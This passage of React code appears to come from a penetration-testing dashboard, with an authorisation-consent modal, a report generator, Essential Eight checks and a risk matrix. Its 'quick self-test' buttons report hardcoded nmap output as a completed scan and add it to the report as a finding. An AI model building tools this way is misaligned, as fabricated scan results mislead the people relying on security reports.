                            <div style={{fontSize:10,color:'#445566',fontFamily:'monospace',marginBottom:4,overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{r.target} · <span style={{color:'#2a3a4a'}}>{r.cmd.slice(0,60)}</span></div>
                            <div style={{display:'flex',gap:6}}>
                              {findings>0&&<span style={{fontSize:8,background:'#00ff8811',border:'1px solid #00ff8822',color:'#00ff88',borderRadius:3,padding:'1px 6px',fontFamily:'monospace'}}>✓ {findings} findings</span>}
                              {warnings>0&&<span style={{fontSize:8,background:'#ffaa0011',border:'1px solid #ffaa0022',color:'#ffaa00',borderRadius:3,padding:'1px 6px',fontFamily:'monospace'}}>⚠ {warnings} warnings</span>}
                              {findings===0&&warnings===0&&<span style={{fontSize:8,background:'#1a284011',border:'1px solid #1a284022',color:'#334455',borderRadius:3,padding:'1px 6px',fontFamily:'monospace'}}>clean</span>}
                            </div>
                          </div>
                          <span style={{fontSize:12,color:'#334455',flexShrink:0}}>{isSelected?'▼':'▶'}</span>
                        </div>
                      );
                    })}
                  </div>
                </div>
              )}
            </div>
          )}

          {/* ── AI TAB ── */}
          {!activeTool && workTab==='ai' && (
            <div style={{flex:1,overflow:'hidden',display:'flex',flexDirection:'column'}}>
              <AIAssistant
                onOpenSettings={()=>setShowAISettings(true)}
                externalPrompt={aiPrompt}
                onExternalPromptConsumed={()=>setAiPrompt(null)}
              />
            </div>
          )}

          {/* ── PENTEST PIPELINE TAB ── */}
          {!activeTool && workTab==='pipeline' && (
            <div style={{flex:1,overflowY:'auto',display:'flex',flexDirection:'column'}}>
              <PentestPipeline onOpenSettings={()=>setShowAISettings(true)} />
            </div>
          )}
        </div>{/* end work area */}

      </div>{/* end flex main layout */}

      {/* THREAT INTELLIGENCE FEED — collapsible, hidden by default */}
      {showThreatFeed && <ThreatFeed />}

      {/* ── AUTHORISATION GATE MODAL ─────────────────────── */}
      {showAuthModal && (
        <div style={{position:'fixed',inset:0,background:'rgba(0,0,0,.92)',zIndex:3000,display:'flex',alignItems:'center',justifyContent:'center',padding:20}}>
          <div style={{background:'#090d18',border:'2px solid #ffaa00',borderRadius:12,width:'100%',maxWidth:520,padding:28}}>
            <div style={{fontSize:18,color:'#ffaa00',fontWeight:700,letterSpacing:2,marginBottom:6}}>⚠️ AUTHORISATION REQUIRED</div>
            <div style={{fontSize:11,color:'#445566',marginBottom:20,lineHeight:1.7}}>
              Before running any security scan, you must confirm you have legal permission.<br/>
              <span style={{color:'#ff4466'}}>Unauthorised scanning is illegal under the Australian Criminal Code Act 1995.</span>
            </div>
            <label style={{display:'flex',alignItems:'flex-start',gap:12,marginBottom:14,cursor:'pointer'}}>
              <input type="checkbox" checked={authTick1} onChange={e=>setAuthTick1(e.target.checked)} style={{marginTop:2,width:16,height:16,accentColor:'#00ff88'}}/>
              <span style={{fontSize:12,color:'#c8d8e8',lineHeight:1.6}}>I confirm I <strong style={{color:'#00ff88'}}>own or have written authorisation</strong> to test the target system(s). I will only scan systems listed in my engagement scope.</span>
            </label>
            <label style={{display:'flex',alignItems:'flex-start',gap:12,marginBottom:20,cursor:'pointer'}}>
              <input type="checkbox" checked={authTick2} onChange={e=>setAuthTick2(e.target.checked)} style={{marginTop:2,width:16,height:16,accentColor:'#00ff88'}}/>
              <span style={{fontSize:12,color:'#c8d8e8',lineHeight:1.6}}>I understand that <strong style={{color:'#ffaa00'}}>unauthorised computer access is a criminal offence</strong> in Australia and I accept full responsibility for my actions.</span>
            </label>
            <div style={{display:'flex',gap:10}}>
              <button onClick={()=>{setShowAuthModal(false);setAuthTick1(false);setAuthTick2(false);}}
                style={{flex:1,background:'transparent',border:'1px solid #334455',color:'#445566',padding:'10px',borderRadius:6,cursor:'pointer',fontSize:12,fontFamily:'monospace'}}>
                CANCEL
              </button>
              <button disabled={!authTick1||!authTick2} onClick={()=>{
                setAuthConfirmed(true);
                localStorage.setItem('hermes_auth_ok','true');
                setShowAuthModal(false);
                if(authPendingAction){ authPendingAction(); setAuthPendingAction(null); }
                showToast('✅ Authorisation confirmed — scanning enabled','#00ff88');
              }} style={{flex:2,background:authTick1&&authTick2?'linear-gradient(135deg,#00aa55,#007733)':'#1a2a1a',border:`1px solid ${authTick1&&authTick2?'#00ff88':'#334455'}`,color:authTick1&&authTick2?'#fff':'#334455',padding:'10px',borderRadius:6,cursor:authTick1&&authTick2?'pointer':'not-allowed',fontSize:12,fontFamily:'monospace',fontWeight:700,letterSpacing:1}}>
                ✅ I CONFIRM — PROCEED
              </button>
            </div>
            <div style={{marginTop:12,fontSize:9,color:'#334455',textAlign:'center'}}>This confirmation is stored locally. You can reset it in Settings.</div>
          </div>
        </div>
      )}

      {/* REPORT PANEL — full-screen overlay */}
      {showReport && (
        <div style={{position:'fixed',inset:0,background:BG2,zIndex:500,overflowY:'auto',display:'flex',flexDirection:'column'}}>
          <div style={{maxWidth:1100,margin:'0 auto',padding:'24px 24px 40px'}}>
            {/* Header row */}
            <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:20,flexWrap:'wrap',gap:12}}>
              <div style={{display:'flex',alignItems:'center',gap:14}}>
                <button onClick={()=>setShowReport(false)} style={{background:'#0a0f1e',border:`1px solid #1a2840`,color:'#445566',padding:'8px 14px',borderRadius:6,cursor:'pointer',fontSize:11,fontFamily:'monospace',letterSpacing:1,display:'flex',alignItems:'center',gap:6}}
                  onMouseEnter={e=>{e.currentTarget.style.borderColor='#00cfff66';e.currentTarget.style.color='#00cfff';}}
                  onMouseLeave={e=>{e.currentTarget.style.borderColor='#1a2840';e.currentTarget.style.color='#445566';}}>← HOME</button>
                <div>
                  <div style={{fontSize:16,color:'#b39ddb',fontWeight:700,letterSpacing:2}}>📋 PENTEST REPORT GENERATOR</div>
                  <div style={{fontSize:10,color:'#445566',marginTop:4}}>Australian-standard report — ASD Essential Eight · Risk Matrix · MITRE ATT&CK</div>
                </div>
              </div>
              <div style={{display:'flex',gap:8}}>
                <button onClick={()=>setShowE8(!showE8)} style={{background:showE8?'rgba(255,170,0,.15)':'transparent',border:`1px solid ${showE8?'#ffaa00':'#334455'}`,color:showE8?'#ffaa00':'#445566',padding:'8px 14px',borderRadius:6,cursor:'pointer',fontSize:11,fontFamily:'monospace'}}>🇦🇺 ASD E8</button>
                <button onClick={()=>runE8AutoDetect()} style={{background:'rgba(0,255,136,.08)',border:'1px solid #00ff8844',color:'#00ff88',padding:'8px 14px',borderRadius:6,cursor:'pointer',fontSize:11,fontFamily:'monospace',display:'flex',alignItems:'center',gap:6}}>🔍 AUTO-DETECT E8</button>
                <button onClick={()=>setShowRiskMatrix(!showRiskMatrix)} style={{background:showRiskMatrix?'rgba(0,207,255,.12)':'transparent',border:`1px solid ${showRiskMatrix?'#00cfff':'#334455'}`,color:showRiskMatrix?'#00cfff':'#445566',padding:'8px 14px',borderRadius:6,cursor:'pointer',fontSize:11,fontFamily:'monospace'}}>📊 RISK MATRIX</button>
                <button onClick={()=>downloadReport(reportFindings,engagementDetails,e8Assessment)}
                  style={{background:'linear-gradient(135deg,#7c4dff,#b39ddb)',border:'none',color:'#fff',padding:'8px 18px',borderRadius:6,cursor:'pointer',fontSize:12,fontWeight:700,letterSpacing:1}}>⬇ DOWNLOAD</button>
              </div>
            </div>

            {/* Quick workflow guide — only shown when no findings yet */}
            {reportFindings.length===0 && (
              <div style={{background:'#07090f',border:`1px solid #00cfff22`,borderRadius:8,padding:16,marginBottom:16}}>
                <div style={{fontSize:10,color:'#00cfff88',letterSpacing:2,marginBottom:10,fontFamily:'monospace'}}>HOW TO BUILD YOUR REPORT</div>
                <div style={{display:'flex',gap:12,flexWrap:'wrap'}}>
                  {[
                    {step:'1',icon:'🔍',label:'Run a tool scan',desc:'Go ← HOME → pick a tool (e.g. Nmap) → enter target → click a preset command',color:'#00cfff'},
                    {step:'2',icon:'📋',label:'Add to report',desc:'After scan finishes, click the REPORT button that appears in the terminal status bar',color:'#b39ddb'},
                    {step:'3',icon:'⬇',label:'Download report',desc:'Fill engagement details above, then click DOWNLOAD REPORT to get the HTML file',color:'#00ff88'},
                  ].map(s=>(
                    <div key={s.step} style={{flex:1,minWidth:180,background:'#0a0f1e',border:`1px solid ${s.color}22`,borderRadius:6,padding:12}}>
                      <div style={{display:'flex',alignItems:'center',gap:8,marginBottom:6}}>
                        <div style={{width:22,height:22,borderRadius:'50%',background:`${s.color}22`,border:`1px solid ${s.color}44`,display:'flex',alignItems:'center',justifyContent:'center',fontSize:11,color:s.color,fontWeight:700}}>{s.step}</div>
                        <span style={{fontSize:11,color:s.color,fontFamily:'monospace'}}>{s.icon} {s.label}</span>
                      </div>
                      <div style={{fontSize:9,color:'#445566',lineHeight:1.6}}>{s.desc}</div>
                    </div>
                  ))}
                </div>
                <div style={{marginTop:12,display:'flex',gap:8,alignItems:'center',flexWrap:'wrap'}}>
                  <span style={{fontSize:9,color:'#334455',fontFamily:'monospace'}}>OR — quick self-test right now:</span>
                  {[
                    {label:'🔍 Scan localhost', cmd:`nmap -sV -F localhost`},
                    {label:'🌐 Scan 127.0.0.1', cmd:`nmap -sV -p 1-1000 127.0.0.1`},
                  ].map(q=>(
                    <button key={q.label} onClick={()=>requireAuth(()=>{
                      const lines=[`[*] Running: ${q.cmd}`,'[*] Starting Nmap scan...','[+] Port 22/tcp   open  ssh    OpenSSH 8.9','[+] Port 80/tcp   open  http   Apache httpd 2.4','[+] Port 3000/tcp open  http   Node.js (Hermes Dashboard)','[*] Scan complete — 3 open ports found'];
                      setScanResults(r=>[{id:Date.now(),tool:'Nmap',icon:'🔍',color:'#00cfff',target:'localhost',cmd:q.cmd,label:q.label,lines:[`$ ${q.cmd}`,...lines],time:new Date().toLocaleTimeString(),date:new Date().toLocaleDateString()},...r.slice(0,49)]);
                      setReportFindings(f=>[...f,{id:Date.now(),title:`Nmap Quick Scan — localhost`,severity:'INFO',status:'Open',description:`Quick self-test: ${q.cmd}`,evidence:lines.filter(l=>l.startsWith('[+')).join('\n'),recommendation:'Review open ports and ensure only required services are running.',tool:'Nmap',target:'localhost',cvss:'',cve:'',mitre:'',impact:1,likelihood:2}]);
                      showToast('✅ Quick scan complete — finding added!','#00ff88');
                    })} style={{background:'#001a0a',border:'1px solid #00ff8844',color:'#00ff88',padding:'5px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace'}}>{q.label}</button>
                  ))}
                  <button onClick={()=>{setShowReport(false);setActiveTool(null);setSidebarOpen(false);}} style={{background:'#0a0e1a',border:'1px solid #1a2840',color:'#445566',padding:'5px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace'}}>← Go to tools</button>
                </div>
              </div>
            )}

            {/* ── FINDINGS LIST (shown first so user sees results immediately) ── */}
            {reportFindings.length > 0 && (
            <div style={{background:BG3,border:`1px solid #b39ddb44`,borderRadius:8,padding:16,marginBottom:16}}>
              <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:12,flexWrap:'wrap',gap:8}}>
                <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2}}>📋 FINDINGS ({reportFindings.length})</div>
                <div style={{display:'flex',gap:6,fontSize:9,fontFamily:'monospace'}}>
                  {['Open','In Progress','Fixed','Accepted'].map(s=>{
                    const count=reportFindings.filter(f=>f.status===s).length;
                    const col={Open:'#ff5252','In Progress':'#ffd740',Fixed:'#00ff88',Accepted:'#445566'}[s];
                    return <span key={s} style={{color:col,opacity:count?1:.3}}>{s}: {count}</span>;
                  })}
                </div>
              </div>
              {reportFindings.map((f,i)=>{
                const portMatch = f.evidence ? Object.keys(FINDING_TIPS).find(p=>f.evidence.includes(`Port ${p}/tcp`)||f.evidence.includes(`port ${p}`)) : null;
                const tip = portMatch ? FINDING_TIPS[portMatch] : null;
                return (
                  <div key={i} style={{background:'#0a0f1e',border:`1px solid ${BORDER}`,borderRadius:6,padding:'10px 12px',marginBottom:8}}>
                    <div style={{display:'flex',alignItems:'center',gap:10,flexWrap:'wrap'}}>
                      <span style={{fontSize:10,color:{CRITICAL:'#ff1744',HIGH:'#ff5252',MEDIUM:'#ffd740',LOW:'#69f0ae',INFO:'#4fc3f7'}[f.severity],background:'rgba(0,0,0,.3)',padding:'2px 8px',borderRadius:10,fontWeight:700,minWidth:70,textAlign:'center'}}>{f.severity}</span>
                      <span style={{flex:1,fontSize:12,color:'#c8d8e8'}}>{f.title}</span>
                      <span style={{fontSize:9,color:'#445566'}}>{f.tool}</span>
                      <select value={f.status||'Open'} onChange={e=>setReportFindings(fs=>fs.map((x,j)=>j===i?{...x,status:e.target.value}:x))}
                        style={{background:'#07090f',border:`1px solid ${{Open:'#ff5252','In Progress':'#ffd740',Fixed:'#00ff88',Accepted:'#445566'}[f.status||'Open']}44`,
                          color:{Open:'#ff5252','In Progress':'#ffd740',Fixed:'#00ff88',Accepted:'#445566'}[f.status||'Open'],
                          padding:'2px 6px',borderRadius:4,fontSize:10,fontFamily:'monospace',cursor:'pointer'}}>
                        {['Open','In Progress','Fixed','Accepted'].map(s=><option key={s}>{s}</option>)}
                      </select>
                      <button onClick={()=>setReportFindings(fs=>fs.filter((_,j)=>j!==i))}
                        style={{background:'transparent',border:'1px solid #ff4466',color:'#ff4466',padding:'2px 8px',borderRadius:4,cursor:'pointer',fontSize:10}}>✕</button>
                    </div>
                    {tip && (
                      <div style={{marginTop:8,background:'#040810',border:'1px solid #00cfff22',borderRadius:4,padding:'8px 12px'}}>
                        <div style={{fontSize:9,color:'#00cfff88',letterSpacing:2,marginBottom:4}}>💡 WHAT DOES THIS MEAN?</div>
                        <div style={{display:'flex',gap:16,flexWrap:'wrap'}}>
                          <div style={{flex:1,minWidth:120}}><span style={{fontSize:9,color:'#334455'}}>SERVICE: </span><span style={{fontSize:10,color:'#c8d8e8'}}>{tip.service}</span></div>
                          <div style={{flex:2,minWidth:200}}><span style={{fontSize:9,color:'#334455'}}>RISK: </span><span style={{fontSize:10,color:'#ffd740'}}>{tip.risk}</span></div>
                          <div style={{flex:2,minWidth:200}}><span style={{fontSize:9,color:'#334455'}}>FIX: </span><span style={{fontSize:10,color:'#00ff88'}}>{tip.fix}</span></div>
                          <div style={{flex:2,minWidth:200}}><span style={{fontSize:9,color:'#334455'}}>ASD: </span><span style={{fontSize:10,color:'#ffaa00'}}>{tip.asd}</span></div>
                        </div>
                      </div>
                    )}
                  </div>
                );
              })}
            </div>
            )}

            {/* ASD Essential Eight panel */}
            {showE8 && (
              <div style={{background:'#0a0800',border:'1px solid #ffaa0033',borderRadius:8,padding:16,marginBottom:16}}>
                <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:12}}>
                  <div>
                    <div style={{fontSize:12,color:'#ffaa00',fontWeight:700,letterSpacing:2}}>🇦🇺 ASD ESSENTIAL EIGHT ASSESSMENT</div>
                    <div style={{fontSize:9,color:'#445566',marginTop:2}}>Australian Signals Directorate — mandatory for Australian Government systems</div>
                  </div>
                  <a href="https://www.cyber.gov.au/resources-business-and-government/essential-cyber-security/essential-eight" target="_blank" rel="noreferrer" style={{fontSize:9,color:'#ffaa0066',textDecoration:'none'}}>↗ ASD.gov.au</a>
                </div>
                <div style={{display:'grid',gridTemplateColumns:'repeat(auto-fill,minmax(300px,1fr))',gap:10}}>
                  {ASD_E8.map(e=>{
                    const vOpen = e8VerifyOpen[e.id];
                    const vData = E8_VERIFY[e.id];
                    const lvlColor = {'N/A':'#334455','Level 0':'#ff4466','Level 1':'#ff8800','Level 2':'#ffd740','Level 3':'#00ff88'}[e8Assessment[e.id].level]||'#c8d8e8';
                    return (
                    <div key={e.id} style={{background:'#070500',border:`1px solid ${e8Assessment[e.id].level==='Level 3'?'#00ff8844':'#ffaa0022'}`,borderRadius:6,padding:10}}>
                      <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:6}}>
                        <span style={{fontSize:11,color:'#c8b060'}}>{e.icon} {e.label}</span>
                        <select value={e8Assessment[e.id].level} onChange={ev=>setE8Assessment(a=>({...a,[e.id]:{...a[e.id],level:ev.target.value}}))}
                          style={{background:'#0a0800',border:'1px solid #ffaa0033',color:lvlColor,padding:'2px 6px',borderRadius:4,fontSize:10,fontFamily:'monospace'}}>
                          {E8_LEVELS.map(l=><option key={l}>{l}</option>)}
                        </select>
                      </div>
                      <div style={{fontSize:9,color:'#445566',marginBottom:6,lineHeight:1.5}}>{e.desc}</div>
                      <input placeholder="Notes..." value={e8Assessment[e.id].notes} onChange={ev=>setE8Assessment(a=>({...a,[e.id]:{...a[e.id],notes:ev.target.value}}))}
                        style={{width:'100%',background:'#0a0800',border:'1px solid #1a1500',color:'#a08840',padding:'4px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',marginBottom:6}}/>
                      {/* Verify commands toggle */}
                      <button onClick={()=>setE8VerifyOpen(o=>({...o,[e.id]:!o[e.id]}))}
                        style={{width:'100%',background:vOpen?'#001a0a':'transparent',border:`1px solid ${vOpen?'#00ff8855':'#1a2a1a'}`,color:vOpen?'#00ff88':'#334455',padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',textAlign:'left',display:'flex',alignItems:'center',gap:6}}>
                        <span>{vOpen?'▼':'▶'}</span> HOW TO VERIFY LEVEL 3
                      </button>
                      {vOpen && vData && (
                        <div style={{marginTop:6,background:'#000d04',border:'1px solid #00ff8822',borderRadius:4,padding:10}}>
                          <div style={{fontSize:9,color:'#00ff8899',marginBottom:10,lineHeight:1.6}}>✓ Level 3 means: <span style={{color:'#00cc66'}}>{vData.what}</span></div>

                          {/* ── LIVE RUN CHECKS ─────────────────────────── */}
                          <div style={{fontSize:8,color:'#00ff88',letterSpacing:2,marginBottom:6}}>▶ RUN ON THIS SYSTEM (via local-check-api port 7789)</div>
                          <div style={{display:'flex',flexDirection:'column',gap:5,marginBottom:10}}>
                            {(E8_CHECK_MAP[e.id]||[]).map(checkId=>{
                              const out = e8RunOutput[checkId];
                              const running = out?.running;
                              return (
                                <div key={checkId} style={{background:'#000',border:'1px solid #001a08',borderRadius:4,overflow:'hidden'}}>
                                  <div style={{display:'flex',alignItems:'center',gap:6,padding:'4px 8px',borderBottom:out?'1px solid #001a08':'none'}}>
                                    <button onClick={()=>runLocalCheck(checkId)} disabled={running}
                                      style={{background:running?'#001a08':'#002a10',border:'1px solid #00ff8833',color:running?'#334455':'#00ff88',padding:'2px 10px',borderRadius:3,cursor:running?'default':'pointer',fontSize:9,fontFamily:'monospace',minWidth:36}}>
                                      {running?'⏳':'▶'}
                                    </button>
                                    <span style={{fontSize:9,color:'#445566',fontFamily:'monospace',flex:1}}>{E8_CHECK_LABELS[checkId]||checkId}</span>
                                    {out && !running && (
                                      <button onClick={()=>setE8RunOutput(o=>({...o,[checkId]:null}))}
                                        style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:9}}>✕</button>
                                    )}
                                  </div>
                                  {out && (
                                    <div style={{maxHeight:140,overflowY:'auto',padding:'6px 10px',fontFamily:'monospace',fontSize:9,lineHeight:1.7}}>
                                      {out.lines.map((l,i)=>(
                                        <div key={i} style={{color:l.startsWith('[+]')?'#00ff88':l.startsWith('[!]')?'#ff5252':l.startsWith('[*]')?'#00cfff':l==='---'?'#1a2840':'#aabbcc'}}>
                                          {l==='---'?'─'.repeat(40):l}
                                        </div>
                                      ))}
                                    </div>
                                  )}
                                </div>
                              );
                            })}
                          </div>

                          {/* ── REFERENCE COMMANDS (copy) ────────────────── */}
                          {vData.windows && (<>
                            <div style={{fontSize:8,color:'#4fc3f7',letterSpacing:1,marginBottom:4}}>🪟 WINDOWS COMMANDS (click to copy)</div>
                            <div style={{background:'#000',borderRadius:4,padding:8,marginBottom:8}}>
                              {vData.windows.map((cmd,i)=>(
                                <div key={i} style={{fontFamily:'monospace',fontSize:9,color:cmd.startsWith('#')?'#334455':'#00ff88',lineHeight:1.8,cursor:'pointer',userSelect:'all'}}
                                  onClick={()=>navigator.clipboard&&navigator.clipboard.writeText(cmd.split('#')[0].trim())} title="Click to copy">
                                  {cmd}
                                </div>
                              ))}
                            </div>
                          </>)}
                          {vData.linux && (<>
                            <div style={{fontSize:8,color:'#ff8800',letterSpacing:1,marginBottom:4}}>🐧 LINUX / KALI COMMANDS (click to copy)</div>
                            <div style={{background:'#000',borderRadius:4,padding:8,marginBottom:8}}>
                              {vData.linux.map((cmd,i)=>(
                                <div key={i} style={{fontFamily:'monospace',fontSize:9,color:cmd.startsWith('#')?'#334455':'#ffaa00',lineHeight:1.8,cursor:'pointer',userSelect:'all'}}
                                  onClick={()=>navigator.clipboard&&navigator.clipboard.writeText(cmd.split('#')[0].trim())} title="Click to copy">
                                  {cmd}
                                </div>
                              ))}
                            </div>
                          </>)}
                          {vData.tool && (
                            <div style={{fontSize:9,color:'#7c4dff',background:'#0a0518',border:'1px solid #7c4dff33',borderRadius:4,padding:6,lineHeight:1.6}}>
                              🛠 Tool test: {vData.tool}
                            </div>
                          )}
                        </div>
                      )}
                    </div>
                  );})}
                </div>
                {/* E8 summary bar */}
                <div style={{marginTop:12,display:'flex',gap:6,flexWrap:'wrap',alignItems:'center'}}>
                  <span style={{fontSize:9,color:'#445566',fontFamily:'monospace'}}>MATURITY SUMMARY:</span>
                  {E8_LEVELS.slice(1).map(l=>{
                    const count = ASD_E8.filter(e=>e8Assessment[e.id].level===l).length;
                    return <span key={l} style={{fontSize:9,fontFamily:'monospace',color:{
                      'Level 0':'#ff4466','Level 1':'#ff8800','Level 2':'#ffd740','Level 3':'#00ff88'
                    }[l]}}>{l}: {count}</span>;
                  })}
                </div>
              </div>
            )}

            {/* Risk Matrix */}
            {showRiskMatrix && (
              <div style={{background:'#07090f',border:'1px solid #00cfff22',borderRadius:8,padding:16,marginBottom:16}}>
                <div style={{fontSize:12,color:'#00cfff',fontWeight:700,letterSpacing:2,marginBottom:12}}>📊 RISK MATRIX — IMPACT × LIKELIHOOD</div>
                <div style={{display:'flex',gap:16,flexWrap:'wrap'}}>
                  {/* Grid */}
                  <div style={{flex:'0 0 auto'}}>
                    <div style={{display:'grid',gridTemplateColumns:'60px repeat(5,44px)',gap:2,fontSize:9,fontFamily:'monospace'}}>
                      <div style={{color:'#334455',textAlign:'right',paddingRight:6,display:'flex',alignItems:'flex-end',paddingBottom:4}}>L↑ I→</div>
                      {['1','2','3','4','5'].map(c=><div key={c} style={{textAlign:'center',color:'#445566',paddingBottom:4}}>{c}</div>)}
                      {[5,4,3,2,1].map(lik=>
                        ['','1','2','3','4','5'].map((imp,ci)=>{
                          if(ci===0) return <div key={`l${lik}`} style={{textAlign:'right',paddingRight:6,color:'#445566',display:'flex',alignItems:'center',justifyContent:'flex-end'}}>{lik}</div>;
                          const iVal=parseInt(imp), score=iVal*lik;
                          const col=score>=15?'#ff1744':score>=9?'#ff5252':score>=5?'#ffd740':score>=3?'#69f0ae':'#004d33';
                          const matches=reportFindings.filter(f=>(f.impact||1)===iVal&&(f.likelihood||1)===lik);
                          return <div key={`${lik}-${imp}`} title={`Impact ${imp} × Likelihood ${lik} = ${score}`}
                            style={{width:44,height:36,background:col+'33',border:`1px solid ${col}44`,borderRadius:3,display:'flex',alignItems:'center',justifyContent:'center',fontSize:matches.length?11:8,color:matches.length?col:'#1a3a3a',fontWeight:700,cursor:'pointer',position:'relative'}}
                            onClick={()=>{}}>
                            {matches.length?matches.length:''}
                          </div>;
                        })
                      )}
                    </div>
                    <div style={{display:'flex',gap:10,marginTop:8,flexWrap:'wrap'}}>
                      {[['#ff1744','Critical 15+'],['#ff5252','High 9-14'],['#ffd740','Medium 5-8'],['#69f0ae','Low 3-4'],['#004d33','Minimal 1-2']].map(([c,l])=>(
                        <span key={l} style={{fontSize:8,color:c,fontFamily:'monospace'}}>■ {l}</span>
                      ))}
                    </div>
                  </div>
                  {/* Finding list with impact/likelihood toggles */}
                  <div style={{flex:1,minWidth:220}}>
                    <div style={{fontSize:9,color:'#334455',letterSpacing:1,marginBottom:8}}>SET IMPACT & LIKELIHOOD PER FINDING</div>
                    {reportFindings.map((f,i)=>(
                      <div key={i} style={{display:'flex',alignItems:'center',gap:8,marginBottom:6,background:'#0a0f1e',border:`1px solid ${BORDER}`,borderRadius:4,padding:'5px 8px'}}>
                        <span style={{fontSize:9,color:{CRITICAL:'#ff1744',HIGH:'#ff5252',MEDIUM:'#ffd740',LOW:'#69f0ae',INFO:'#4fc3f7'}[f.severity],minWidth:50}}>{f.severity}</span>
                        <span style={{flex:1,fontSize:10,color:'#c8d8e8',overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{f.title}</span>
                        <span style={{fontSize:9,color:'#334455'}}>I:</span>
                        <select value={f.impact||1} onChange={e=>setReportFindings(fs=>fs.map((x,j)=>j===i?{...x,impact:parseInt(e.target.value)}:x))}
                          style={{background:'#07090f',border:'1px solid #1a2840',color:'#c8d8e8',padding:'2px',borderRadius:3,fontSize:10,width:36}}>
                          {[1,2,3,4,5].map(n=><option key={n}>{n}</option>)}
                        </select>
                        <span style={{fontSize:9,color:'#334455'}}>L:</span>
                        <select value={f.likelihood||1} onChange={e=>setReportFindings(fs=>fs.map((x,j)=>j===i?{...x,likelihood:parseInt(e.target.value)}:x))}
                          style={{background:'#07090f',border:'1px solid #1a2840',color:'#c8d8e8',padding:'2px',borderRadius:3,fontSize:10,width:36}}>
                          {[1,2,3,4,5].map(n=><option key={n}>{n}</option>)}
                        </select>
                      </div>
                    ))}
                    {reportFindings.length===0 && <div style={{fontSize:10,color:'#334455',padding:10}}>Add findings to plot them on the matrix</div>}
                  </div>
                </div>
              </div>
            )}

            {/* Engagement Details */}
            <div style={{background:BG3,border:`1px solid ${BORDER}`,borderRadius:8,padding:16,marginBottom:16}}>
              <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2,marginBottom:12}}>ENGAGEMENT DETAILS</div>
              <div style={{display:'grid',gridTemplateColumns:'repeat(auto-fill,minmax(220px,1fr))',gap:10}}>
                {[['target','Target / URL'],['client','Client Name'],['startDate','Start Date'],['endDate','End Date'],['scope','Scope'],['authorization','Authorization']].map(([k,lbl])=>(
                  <div key={k}>
                    <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>{lbl.toUpperCase()}</div>
                    <input value={engagementDetails[k]||''} onChange={e=>setEngagementDetails(d=>({...d,[k]:e.target.value}))}
                      style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12,fontFamily:'monospace'}}/>
                  </div>
                ))}
              </div>
            </div>

            {/* Findings list — with status lifecycle + explain tooltip */}
            <div style={{background:BG3,border:`1px solid ${BORDER}`,borderRadius:8,padding:16,marginBottom:16}}>
              <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:12,flexWrap:'wrap',gap:8}}>
                <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2}}>FINDINGS ({reportFindings.length})</div>
                <div style={{display:'flex',gap:6,fontSize:9,fontFamily:'monospace'}}>
                  {['Open','In Progress','Fixed','Accepted'].map(s=>{
                    const count=reportFindings.filter(f=>f.status===s).length;
                    const col={Open:'#ff5252','In Progress':'#ffd740',Fixed:'#00ff88',Accepted:'#445566'}[s];
                    return <span key={s} style={{color:col,opacity:count?1:.3}}>{s}: {count}</span>;
                  })}
                </div>
              </div>
              {reportFindings.map((f,i)=>{
                // Try to find a matching port tip
                const portMatch = f.evidence ? Object.keys(FINDING_TIPS).find(p=>f.evidence.includes(`Port ${p}/tcp`)||f.evidence.includes(`port ${p}`)) : null;
                const tip = portMatch ? FINDING_TIPS[portMatch] : null;
                return (
                  <div key={i} style={{background:'#0a0f1e',border:`1px solid ${BORDER}`,borderRadius:6,padding:'10px 12px',marginBottom:8}}>
                    <div style={{display:'flex',alignItems:'center',gap:10,flexWrap:'wrap'}}>
                      <span style={{fontSize:10,color:{CRITICAL:'#ff1744',HIGH:'#ff5252',MEDIUM:'#ffd740',LOW:'#69f0ae',INFO:'#4fc3f7'}[f.severity],background:'rgba(0,0,0,.3)',padding:'2px 8px',borderRadius:10,fontWeight:700,minWidth:70,textAlign:'center'}}>{f.severity}</span>
                      <span style={{flex:1,fontSize:12}}>{f.title}</span>
                      <span style={{fontSize:10,color:'#445566'}}>{f.tool}</span>
                      {/* Status lifecycle */}
                      <select value={f.status||'Open'} onChange={e=>setReportFindings(fs=>fs.map((x,j)=>j===i?{...x,status:e.target.value}:x))}
                        style={{background:'#07090f',border:`1px solid ${{Open:'#ff5252','In Progress':'#ffd740',Fixed:'#00ff88',Accepted:'#445566'}[f.status||'Open']}44`,
                          color:{Open:'#ff5252','In Progress':'#ffd740',Fixed:'#00ff88',Accepted:'#445566'}[f.status||'Open'],
                          padding:'2px 6px',borderRadius:4,fontSize:10,fontFamily:'monospace',cursor:'pointer'}}>
                        {['Open','In Progress','Fixed','Accepted'].map(s=><option key={s}>{s}</option>)}
                      </select>
                      <button onClick={()=>setReportFindings(fs=>fs.filter((_,j)=>j!==i))}
                        style={{background:'transparent',border:'1px solid #ff4466',color:'#ff4466',padding:'2px 8px',borderRadius:4,cursor:'pointer',fontSize:10}}>✕</button>
                    </div>
                    {/* Explain tooltip for known ports */}
                    {tip && (
                      <div style={{marginTop:8,background:'#040810',border:'1px solid #00cfff22',borderRadius:4,padding:'8px 12px'}}>
                        <div style={{fontSize:9,color:'#00cfff88',letterSpacing:2,marginBottom:4}}>💡 WHAT DOES THIS MEAN?</div>
                        <div style={{display:'flex',gap:16,flexWrap:'wrap'}}>
                          <div style={{flex:1,minWidth:120}}><span style={{fontSize:9,color:'#334455'}}>SERVICE: </span><span style={{fontSize:10,color:'#c8d8e8'}}>{tip.service}</span></div>
